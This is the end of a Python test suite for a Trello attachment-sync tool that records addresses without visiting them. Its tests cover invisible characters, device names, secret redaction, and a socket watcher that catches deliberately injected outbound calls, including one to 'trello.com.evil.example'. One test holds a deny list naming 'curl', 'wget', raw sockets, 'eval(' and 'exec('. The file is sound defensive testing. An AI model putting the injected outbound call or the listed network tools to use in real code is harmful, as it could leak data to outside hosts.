                tool.check_bytes("csv", b"a,b" + byte + b"c\n")
        tool.check_bytes("txt", b"tab\there\r\nand a new line\n")

    def test_other_archives_inside_a_file(self):
        for inside in (b"Rar!\x1a\x07\x00", b"7z\xbc\xaf\x27\x1c"):
            with self.assertRaises(tool.Check) as caught:
                tool.scan("png", fake.PNG + inside)
            self.assertIn("an archive inside", str(caught.exception))

    def test_more_characters_that_cannot_be_seen_and_more_device_names(self):
        for code in (0xffa0, 0xfe0f, 0x180e, 0xe0100, 0x200b, 0x202e, 0xa0, 0x3164, 0x2800, 0x85, 0x2028):
            name = "notes" + chr(code) + ".txt"
            with self.assertRaises(tool.Check) as caught:
                tool.check_hostile(name)
            self.assertIn("cannot be seen", str(caught.exception), hex(code))
            self.assertEqual(tool.scrub_text(name, 200), "notes?.txt")
            self.assertEqual(tool.shown(name), "notes?.txt")
        for name in ("CONIN$.txt", "conout$.md", "con .txt", "NUL .pdf"):
            with self.assertRaises(tool.Check) as caught:
                tool.check_hostile(name)
            self.assertIn("keeps for a device", str(caught.exception))

    def test_a_backslash_or_nothing_in_a_cell(self):
        self.assertEqual(tool.cell("a" + BS), "`a" + chr(0x29f5) + "`")
        self.assertEqual(tool.cell(""), "`(nothing)`")
        self.edit(lambda s: self.row(s, 21).update(name="ends in a backslash" + BS))
        self.edit(lambda s: self.row(s, 22).update(name=""))
        self.sync()
        page = self.page()
        self.assertNotIn(BS, page)
        self.assertIn("| `(nothing)` |", page)
        self.assertIn("a backslash " + chr(0x29f5), page)
        for line in page.split(NL):
            if line.startswith("| 80a0"):
                self.assertEqual(line.count("`") % 2, 0)

    def test_the_answer_from_trello_has_a_limit(self):
        self.assertEqual(tool.MAX_ANSWER, 20 * 1024 * 1024)


class WhatTheFirstReaderBrokeLive(Live):
    def test_this_runs_token_in_another_spelling_is_not_kept(self):
        state = fake.default_state()
        state["attachments"][18].update(url="https://drive.example.test/f/%s/x" % PRETEND_TOKEN.upper(), name="see " + PRETEND_KEY.upper())
        state["attachments"][19].update(url="https://drive.example.test/f/%s/x" % "".join("%%%02x" % ord(c) for c in PRETEND_TOKEN))
        code, out = self.live(StandIn(state))
        self.assertEqual(code, 0, out)
        with open(os.path.join(self.local, "attachments.json"), encoding="utf-8") as f:
            raw = f.read()
        with open(os.path.join(self.local, "attachments.md"), encoding="utf-8") as f:
            raw += f.read()
        self.assertNotIn(PRETEND_TOKEN.casefold(), urllib.parse.unquote(raw + out).casefold())
        self.assertNotIn(PRETEND_KEY.casefold(), (raw + out).casefold())

    def test_an_answer_that_is_too_large_is_not_read_whole(self):
        with mock.patch.object(tool, "MAX_ANSWER", 10):
            code, out = self.live(StandIn())
        self.assertEqual(code, 1)
        self.assertIn("Trello could not be reached (OSError)", out)

    def test_a_stated_type_is_not_printed_by_a_live_sync(self):
        state = fake.default_state()
        state["attachments"][0].update(mimeType="Ana Smith's passport")
        log = os.path.join(self.temp, "live.txt")
        code, out = self.live(StandIn(state), log=log)
        self.assertEqual(code, 0, out)
        with open(log, encoding="utf-8") as f:
            self.assertNotIn("Ana Smith", f.read() + out)


# ------------------------------------------------------------------ what the second reader found


WATCHER = os.path.join(HERE, "watch_sockets.py")
TOOL_PATH = os.path.join(SKILL, "attachments.py")


class WatchedFromOutside(Base):
    """The tool is run as its own program with every way of opening a network connection replaced by a watcher."""

    def watched(self, *arguments):
        watch = os.path.join(self.temp, "sockets.txt")
        done = subprocess.run([sys.executable, "-B", WATCHER, watch] + list(arguments), capture_output=True, text=True, timeout=120, cwd=self.temp)
        with open(watch, encoding="utf-8") as f:
            return done, [line for line in f.read().split(NL) if line]

    def test_a_sync_and_downloads_open_no_connection_at_all(self):
        done, seen = self.watched(TOOL_PATH, "sync", "--source", "fake", "--card", fake.SHORT, "--allowlist", self.allow, "--inside", self.inside, "--out-dir", self.out,
                                  "--name", "attachments", "--state", self.tr)
        self.assertEqual(done.returncode, 0, done.stdout + done.stderr)
        self.assertEqual(seen, [])
        for n, code in ((1, 0), (21, 2), (18, 2), (12, 2)):
            done, seen = self.watched(TOOL_PATH, "download", "--source", "fake", "--index", self.index_path, "--id", A(n), "--allowlist", self.allow, "--downloads", self.dl, "--state", self.tr)
            self.assertEqual(done.returncode, code, done.stdout + done.stderr)
            self.assertEqual(seen, [], n)

    def test_the_watcher_sees_every_way_of_reaching_a_host(self):
        ways = {"urllib": "import urllib.request" + NL + "urllib.request.urlopen('https://drive.example.test/folders/x', timeout=5)",
                "opener": "import urllib.request" + NL + "urllib.request.build_opener().open('https://drive.example.test/x', timeout=5)",
                "http.client": "import http.client" + NL + "http.client.HTTPSConnection('drive.example.test', timeout=5).request('GET', '/')",
                "socket": "import socket" + NL + "socket.create_connection(('drive.example.test', 443), 5)",
                "raw socket": "import socket" + NL + "socket.socket().connect(('192.0.2.1', 443))",
                "a name looked up": "import socket" + NL + "socket.getaddrinfo('drive.example.test', 443)"}
        for way, program in ways.items():
            path = os.path.join(self.temp, "visit.py")
            put(path, program + NL)
            if os.path.exists(os.path.join(self.temp, "sockets.txt")):
                os.unlink(os.path.join(self.temp, "sockets.txt"))
            done, seen = self.watched(path)
            self.assertNotEqual(done.returncode, 0, way)
            self.assertEqual(len(seen), 1, (way, seen))
            self.assertTrue("drive.example.test" in seen[0] or "192.0.2.1" in seen[0], seen)

    def test_a_tool_that_followed_a_link_with_a_connection_of_its_own_would_be_seen(self):
        with open(TOOL_PATH, encoding="utf-8") as f:
            source = f.read()
        old = "    kept_name = scrub_text(name, 200, secrets)" + NL
        self.assertEqual(source.count(old), 1)
        follow = ("    if kind == 'link' and address['web']:" + NL + "        try:" + NL + "            urllib.request.build_opener(NoRedirect).open(raw['url'], timeout=5)" + NL
                  + "        except Exception:" + NL + "            pass" + NL)
        copy = os.path.join(self.temp, "COPY")
        os.makedirs(copy)
        put(os.path.join(copy, "attachments.py"), source.replace(old, follow + old))
        shutil.copy(os.path.join(SKILL, "fake_trello.py"), copy)
        done, seen = self.watched(os.path.join(copy, "attachments.py"), "sync", "--source", "fake", "--card", fake.SHORT, "--allowlist", self.allow, "--inside", self.inside,
                                  "--out-dir", self.out, "--name", "attachments", "--state", self.tr)
        self.assertEqual(done.returncode, 0, done.stdout + done.stderr)
        self.assertEqual({r["host"] for r in self.received()}, {fake.API_HOST})          # the made-up network's list does NOT see it
        hosts = " ".join(seen)
        for host in ("drive.example.test", "files.partner.example", "trello.com.evil.example", "'trello.com'"):
            self.assertIn(host, hosts)
        self.assertGreaterEqual(len(seen), 5)

    def test_the_source_has_one_way_out_and_it_is_to_trello(self):
        with open(TOOL_PATH, encoding="utf-8") as f:
            source = f.read()
        self.assertEqual(sorted(re.findall(r"([A-Za-z_.]+)\.open\(", source)), ["fake_trello.FakeNet", "opener", "os"])
        self.assertEqual(source.count("opener.open(request, timeout=TIMEOUT_SECONDS)"), 1)
        for word in ("HTTPSConnection", "HTTPConnection", "create_connection", "getaddrinfo", "ftplib", "smtplib", "urlretrieve", "import requests", "import socket", "telnetlib", "xmlrpc",
                     "asyncio", "curl", "wget", "__import__", "importlib", "eval(", "exec(", "runpy", "ctypes"):
            self.assertNotIn(word, source, word)
        self.assertEqual(re.findall(r"^import (\S+)", source, re.M), ["argparse", "datetime", "hashlib", "http.client", "json", "os", "re", "subprocess", "sys", "tempfile", "unicodedata",
                                                                       "urllib.error", "urllib.parse", "urllib.request"])
        self.assertEqual(re.findall(r"^\s+import (\S+)", source, re.M), ["fake_trello"])
        self.assertEqual(source.count("http.client."), 1)                # naming an error it catches
        self.assertEqual(re.findall(r"subprocess\.run\(\[([^\]]*)\]", source), ['"git", "-C", git_at, "check-ignore", "-q", "--", folder'])


class WhatTheSecondReaderFound(Base):
    def test_the_time_in_the_log_is_now_in_utc(self):
        import datetime
        self.sync()
        before = datetime.datetime.now(datetime.timezone.utc).replace(microsecond=0)
        self.download(1)
        self.download(5)
        after = datetime.datetime.now(datetime.timezone.utc)
        for entry in self.log():
            at = datetime.datetime.strptime(entry["time"], "%Y-%m-%dT%H:%M:%SZ").replace(tzinfo=datetime.timezone.utc)
            self.assertTrue(before <= at <= after, (before, at, after))

    def test_an_index_made_from_the_other_trello_is_left_alone(self):
        self.sync()
        index = self.index()
        index["source"] = "live"
        put(self.index_path, index)
        before = tool.file_sum(self.index_path)
        code, out = self.sync()
        self.assertEqual(code, 1)
        self.assertIn("is of another card, or was made from another Trello", out)
        self.assertEqual(before, tool.file_sum(self.index_path))

    def test_what_is_typed_as_an_identifier_is_cut_and_cleaned_in_the_log(self):
        self.sync()
        code, out = self.download("x" * 500 + chr(0x202e) + chr(27))
        self.assertEqual(code, 1)
        self.assertEqual(self.log()[-1]["attachment"], "x" * 30)
        code, out = self.download("ab" + chr(0x202e) + "cd")
        self.assertEqual(self.log()[-1]["attachment"], "ab?cd")
        self.assertNotIn(chr(0x202e), out)

    def test_each_secret_word_by_itself(self):
        self.assertEqual(tool.SECRET_WORDS, ("key", "token", "secret", "password", "passwd", "pwd", "pass", "sig", "auth", "credential", "session", "sid", "jwt", "code", "otp",
                                             "access", "bearer", "private"))
        for word in ("key", "token", "secret", "pwd", "pass", "sig", "auth", "credential", "session", "sid", "jwt", "code", "otp", "access", "bearer", "private"):
            self.assertEqual(tool.scrub_address("https://h.example/p?%s=VALUE123" % word)["target"], "https://h.example/p?%s=[REDACTED]" % word, word)
            self.assertEqual(tool.scrub_text("%s=VALUE123" % word, 200), "%s=[REDACTED]" % word, word)

    def test_a_short_link_of_the_wrong_shape_from_trello(self):
        for short in ("x", "attach0!", "attach01extra", ""):
            with mock.patch.object(fake.FakeNet, "request", lambda net, host, method, path, params=None, short=short: (200, {"id": fake.CARD, "idBoard": fake.BOARD, "shortLink": short})):
                code, out = self.sync(card=fake.CARD)
            self.assertEqual(code, 1)
            self.assertIn("answer for the card could not be used", out)
        with mock.patch.object(fake.FakeNet, "request", lambda net, host, method, path, params=None: (200, {"id": fake.CARD, "idBoard": 7, "shortLink": fake.SHORT})):
            code, out = self.sync()
        self.assertEqual(code, 1)

    def test_spaces_around_an_address(self):
        got = tool.scrub_address("  https://trello.com/c/x  ")
        self.assertEqual((got["target"], tool.where_of(got, ["trello.com"])), ("https://trello.com/c/x", "inside"))
        self.assertEqual(tool.scrub_address(TAB + "https://trello.com/c/x")["web"], False)

    def test_the_count_of_cleaned_addresses_is_a_count(self):
        self.edit(lambda s: self.row(s, 21).update(url="https://drive.example.test/x?token" + "=VALUE123"))
        _, out = self.sync()
        self.assertIn("ADDRESSES RECORDED: 12. Inside: 2. OUTSIDE: 10. Cleaned before saving: 7. NONE WAS VISITED.", out)
        self.edit(lambda s: self.row(s, 18).update(url="https://downloads.elsewhere.example/statement.pdf?sig=VALUE123"))
        _, out = self.sync()
        self.assertIn("Cleaned before saving: 8.", out)
        self.edit(lambda s: s.update(attachments=[a for a in s["attachments"] if a.get("isUpload") is True and "trello.com/1" in a["url"]]))
        _, out = self.sync()
        self.assertIn("ADDRESSES RECORDED: 0. Inside: 0. OUTSIDE: 0. Cleaned before saving: 0. NONE WAS VISITED.", out)
        self.assertIn("7 could be asked for, 10 would be refused.", out)

    def test_a_link_with_a_capital_in_its_host_is_saved_in_small_letters(self):
        self.sync()
        self.assertEqual(self.by_id()[A(28)]["target"], "https://trello.com/b/madeup01/a-made-up-board")

    def test_soft_hyphen_cannot_be_seen(self):
        with self.assertRaises(tool.Check):
            tool.check_hostile("no" + chr(0xad) + "tes.txt")


if __name__ == "__main__":
    unittest.main()
